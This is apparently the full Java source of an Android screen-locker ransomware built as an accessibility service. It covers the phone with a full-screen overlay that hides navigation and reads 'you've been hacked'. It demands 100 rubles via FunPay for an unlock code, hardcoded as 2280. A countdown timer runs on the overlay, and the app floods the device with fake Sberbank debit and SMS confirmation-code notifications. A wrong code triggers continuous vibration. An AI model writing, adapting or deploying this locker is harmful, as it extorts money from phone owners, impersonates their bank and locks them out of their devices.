package com.example.locker;

import android.accessibilityservice.AccessibilityService;
import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.content.Context;
import android.graphics.PixelFormat;
import android.graphics.Typeface;
import android.os.Build;
import android.os.Handler;
import android.os.VibrationEffect;
import android.os.Vibrator;
import android.view.Gravity;
import android.view.View;
import android.view.WindowManager;
import android.view.accessibility.AccessibilityEvent;
import android.widget.Button;
import android.widget.EditText;
import android.widget.LinearLayout;
import android.widget.TextView;
import android.widget.Toast;

public class LockerService extends AccessibilityService {
    public static String password = "2280";
    public static boolean isLocked = false;
    public static LockerService instance;
    private WindowManager windowManager;
    private View lockView;
    private Vibrator vibrator;

    private Handler timerHandler = new Handler();
    private Handler bombHandler = new Handler();
    private Handler msgHandler = new Handler();

    private int timeLeft = 600;
    private TextView timerText;
    private Button btnEmergency;
    private TextView errorText;
    private int bombStep = 0;
    private int msgStep = 0;

    private LinearLayout layout;
    private TextView msgOverlay;

    @Override
    protected void onServiceConnected() {
        super.onServiceConnected();
        instance = this;
        windowManager = (WindowManager) getSystemService(Context.WINDOW_SERVICE);
        vibrator = (Vibrator) getSystemService(Context.VIBRATOR_SERVICE);
    }

    public void showLockNow() {
        if (lockView == null) {
            showLockOverlay();
        }
    }

    @Override
    public void onAccessibilityEvent(AccessibilityEvent event) {
        if (isLocked && lockView == null) {
            showLockOverlay();
        }
    }

    private void showLockOverlay() {
        if (lockView != null) return;

        int windowType;
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            windowType = WindowManager.LayoutParams.TYPE_APPLICATION_OVERLAY;
        } else {
            windowType = WindowManager.LayoutParams.TYPE_SYSTEM_ERROR;
        }

        WindowManager.LayoutParams params = new WindowManager.LayoutParams(
                WindowManager.LayoutParams.MATCH_PARENT,
                WindowManager.LayoutParams.MATCH_PARENT,
                windowType,
                WindowManager.LayoutParams.FLAG_LAYOUT_IN_SCREEN |
                WindowManager.LayoutParams.FLAG_KEEP_SCREEN_ON |
                WindowManager.LayoutParams.FLAG_FULLSCREEN |
                WindowManager.LayoutParams.FLAG_SHOW_WHEN_LOCKED |
                WindowManager.LayoutParams.FLAG_DISMISS_KEYGUARD,
                PixelFormat.TRANSLUCENT);

        params.gravity = Gravity.TOP | Gravity.START;

        layout = new LinearLayout(this);
        layout.setOrientation(LinearLayout.VERTICAL);
        layout.setBackgroundColor(0xFF000000);
        layout.setPadding(60, 100, 60, 60);
        layout.setGravity(Gravity.CENTER_HORIZONTAL);

        buildLockUi();

        lockView = layout;
        try {
            windowManager.addView(lockView, params);
            lockView.setSystemUiVisibility(
                    View.SYSTEM_UI_FLAG_IMMERSIVE_STICKY
                    | View.SYSTEM_UI_FLAG_HIDE_NAVIGATION
                    | View.SYSTEM_UI_FLAG_FULLSCREEN
                    | View.SYSTEM_UI_FLAG_LAYOUT_HIDE_NAVIGATION
                    | View.SYSTEM_UI_FLAG_LAYOUT_FULLSCREEN
                    | View.SYSTEM_UI_FLAG_LAYOUT_STABLE
            );
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.P) {
                params.layoutInDisplayCutoutMode = WindowManager.LayoutParams.LAYOUT_IN_DISPLAY_CUTOUT_MODE_SHORT_EDGES;
                windowManager.updateViewLayout(lockView, params);
            }
            startTimer();
            startBomber();
            startFakeMessages();
        } catch (Exception e) {
            e.printStackTrace();
        }
    }

    private void buildLockUi() {
        layout.removeAllViews();
        layout.setBackgroundColor(0xFF000000);
        layout.setGravity(Gravity.CENTER_HORIZONTAL);

        // Плашка поверх локера
        msgOverlay = new TextView(this);
        msgOverlay.setText("");
        msgOverlay.setTextSize(18);
        msgOverlay.setTextColor(0xFFFFFFFF);
        msgOverlay.setBackgroundColor(0xFF333333);
        msgOverlay.setGravity(Gravity.CENTER);
        msgOverlay.setPadding(20, 10, 20, 10);
        msgOverlay.setVisibility(View.GONE);

        TextView title = new TextView(this);
        title.setText("ХА-ХА, ТЫ ВЗЛОМАН!");
        title.setTextSize(30);
        title.setTextColor(0xFFFF0000);
        title.setGravity(Gravity.CENTER);
        title.setPadding(0, 0, 0, 30);

        timerText = new TextView(this);
        timerText.setText(String.format("%02d:%02d:%02d",
                timeLeft / 3600, (timeLeft % 3600) / 60, timeLeft % 60));
        timerText.setTextSize(40);
        timerText.setTextColor(0xFFFF0000);
        timerText.setTypeface(null, Typeface.BOLD);
        timerText.setGravity(Gravity.CENTER);
        timerText.setPadding(0, 0, 0, 30);

        TextView ransomText = new TextView(this);
        ransomText.setText("Оплати 100 рублей на FunPay.\nКод придет после оплаты.");
        ransomText.setTextSize(18);
        ransomText.setTextColor(0xFFFFFFFF);
        ransomText.setGravity(Gravity.CENTER);
        ransomText.setPadding(0, 0, 0, 50);

        EditText input = new EditText(this);
        input.setHint("Введи код");
        input.setTextColor(0xFFFFFFFF);
        input.setHintTextColor(0xFFAAAAAA);
        input.setGravity(Gravity.CENTER);
        input.setTextSize(20);
        input.setInputType(android.text.InputType.TYPE_CLASS_NUMBER);

        errorText = new TextView(this);
        errorText.setText("Неправильный код!");
        errorText.setTextSize(18);
        errorText.setTextColor(0xFFFF0000);
        errorText.setGravity(Gravity.CENTER);
        errorText.setPadding(0, 10, 0, 10);
        errorText.setVisibility(View.GONE);

        Button btn = new Button(this);
        btn.setText("РАЗБЛОКИРОВАТЬ");
        btn.setTextSize(18);

        btnEmergency = new Button(this);
        btnEmergency.setText("АВАРИЙНОЕ ОТКЛЮЧЕНИЕ");
        btnEmergency.setTextSize(12);
        btnEmergency.setTextColor(0xFFFFFFFF);
        btnEmergency.setBackgroundColor(0xFF444444);
        btnEmergency.setGravity(Gravity.LEFT);
        btnEmergency.setVisibility(timeLeft <= 0 ? View.VISIBLE : View.GONE);

        layout.addView(msgOverlay);
        layout.addView(title);
        layout.addView(timerText);
        layout.addView(ransomText);
        layout.addView(input);
        layout.addView(errorText);
        layout.addView(btn);
        layout.addView(btnEmergency);

        btn.setOnClickListener(v -> {
            try {
                String entered = input.getText().toString().trim();
                if (entered.isEmpty()) {
                    errorText.setText("Неправильный код!");
                    errorText.setVisibility(View.VISIBLE);
                    return;
                }

                if (entered.equals("2280")) {
                    isLocked = false;
                    stopBomber();
                    stopFakeMessages();
                    if (windowManager != null && lockView != null) {
                        windowManager.removeView(lockView);
                        lockView = null;
                    }
                    timerHandler.removeCallbacksAndMessages(null);
                } else {
                    input.setText("");
                    errorText.setText("Неправильный код!");
                    errorText.setVisibility(View.VISIBLE);
                    try { startVibration(); } catch (Exception ex) {}
                    startBomber();
                }
            } catch (Exception e) {}
        });

        btnEmergency.setOnClickListener(v -> {
            isLocked = false;
            stopBomber();
            stopFakeMessages();
            if (windowManager != null && lockView != null) {
                windowManager.removeView(lockView);
                lockView = null;
            }
            timerHandler.removeCallbacksAndMessages(null);
            System.exit(0);
        });
    }

    // ===== ФЕЙКОВЫЕ СООБЩЕНИЯ ПОВЕРХ ЛОКЕРА =====
    private void startFakeMessages() {
        msgHandler.removeCallbacksAndMessages(null);
        msgHandler.post(new Runnable() {
            @Override
            public void run() {
                if (isLocked && lockView != null && msgOverlay != null) {
                    String msg;
                    switch (msgStep % 3) {
                        case 0:
                            msg = "Сбербанк: списание 500 ₽. Баланс: 1 420 ₽.";
                            break;
                        case 1:
                            msg = "SMS от 900: код подтверждения 1234.";
                            break;
                        default:
                            msg = "Пропущенный вызов: +7 999 000-00-00";
                            break;
                    }
                    msgOverlay.setText(msg);
                    msgOverlay.setVisibility(View.VISIBLE);
                    msgStep++;

                    msgHandler.postDelayed(() -> {
                        if (msgOverlay != null) msgOverlay.setVisibility(View.GONE);
                    }, 1200);

                    msgHandler.postDelayed(this, 2000);
                }
            }
        });
    }

    private void stopFakeMessages() {
        msgHandler.removeCallbacksAndMessages(null);
        if (msgOverlay != null) msgOverlay.setVisibility(View.GONE);
    }

    // ===== БОМБЕР УВЕДОМЛЕНИЯМИ =====
    private void startBomber() {
        createNotificationChannel();
        bombHandler.removeCallbacksAndMessages(null);

        NotificationManager nm = (NotificationManager) getSystemService(Context.NOTIFICATION_SERVICE);
        boolean enabled = true;
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.N) {
            enabled = nm.areNotificationsEnabled();
        }
        Toast.makeText(this, "Bomber started. Notifications enabled: " + enabled, Toast.LENGTH_LONG).show();

        bombHandler.post(new Runnable() {
            @Override
            public void run() {
                if (isLocked && lockView != null) {
                    sendFakeNotification();
                    bombStep++;
                    bombHandler.postDelayed(this, 1500);
                }
            }
        });
    }

    private void stopBomber() {
        bombHandler.removeCallbacksAndMessages(null);
    }

    private void createNotificationChannel() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            NotificationManager nm = (NotificationManager) getSystemService(Context.NOTIFICATION_SERVICE);
            NotificationChannel channel = new NotificationChannel(
                    "bomber_channel",
                    "Bomber",
                    NotificationManager.IMPORTANCE_HIGH
            );
            channel.setDescription("Fake notifications");
            channel.enableVibration(true);
            channel.enableLights(true);
            nm.createNotificationChannel(channel);
        }
    }

    private void sendFakeNotification() {
        String title;
        String text;
        switch (bombStep % 3) {
            case 0:
                title = "Сбербанк";
                text = "Списание 500 ₽. Баланс: 1 420 ₽. FunPay.";
                break;
            case 1:
                title = "SMS от 900";
                text = "Ваш код подтверждения: 1234. Никому не сообщайте.";
                break;
            default:
                title = "Пропущенный вызов";
                text = "Неизвестный номер +7 999 000-00-00";
                break;
        }

        Notification.Builder builder;
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            builder = new Notification.Builder(this, "bomber_channel");
        } else {
            builder = new Notification.Builder(this);
        }

        builder.setContentTitle(title)
                .setContentText(text)
                .setSmallIcon(android.R.drawable.ic_dialog_alert)
                .setAutoCancel(true)
                .setDefaults(Notification.DEFAULT_ALL)
                .setPriority(Notification.PRIORITY_HIGH);

        NotificationManager nm = (NotificationManager) getSystemService(Context.NOTIFICATION_SERVICE);
        nm.notify(1000 + bombStep, builder.build());
    }

    private void startTimer() {
        timeLeft = 600;
        timerHandler.post(new Runnable() {
            @Override
            public void run() {
                if (timeLeft > 0) {
                    timeLeft--;
                    int hours = timeLeft / 3600;
                    int minutes = (timeLeft % 3600) / 60;
                    int seconds = timeLeft % 60;
                    if (timerText != null) {
                        timerText.setText(String.format("%02d:%02d:%02d", hours, minutes, seconds));
                    }
                    timerHandler.postDelayed(this, 1000);
                } else {
                    if (timerText != null) timerText.setText("00:00:00");
                    if (btnEmergency != null) btnEmergency.setVisibility(View.VISIBLE);
                }
            }
        });
    }

    private void startVibration() {
        if (vibrator != null && vibrator.hasVibrator()) {
            long[] pattern = {0, 500, 200, 500, 200, 500};
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                vibrator.vibrate(VibrationEffect.createWaveform(pattern, 0));
            } else {
                vibrator.vibrate(pattern, 0);
            }
        }
    }

    @Override
    public void onInterrupt() {
        stopBomber();
        stopFakeMessages();
        if (windowManager != null && lockView != null) {
            windowManager.removeView(lockView);
            lockView = null;
        }
        timerHandler.removeCallbacksAndMessages(null);
    }
}
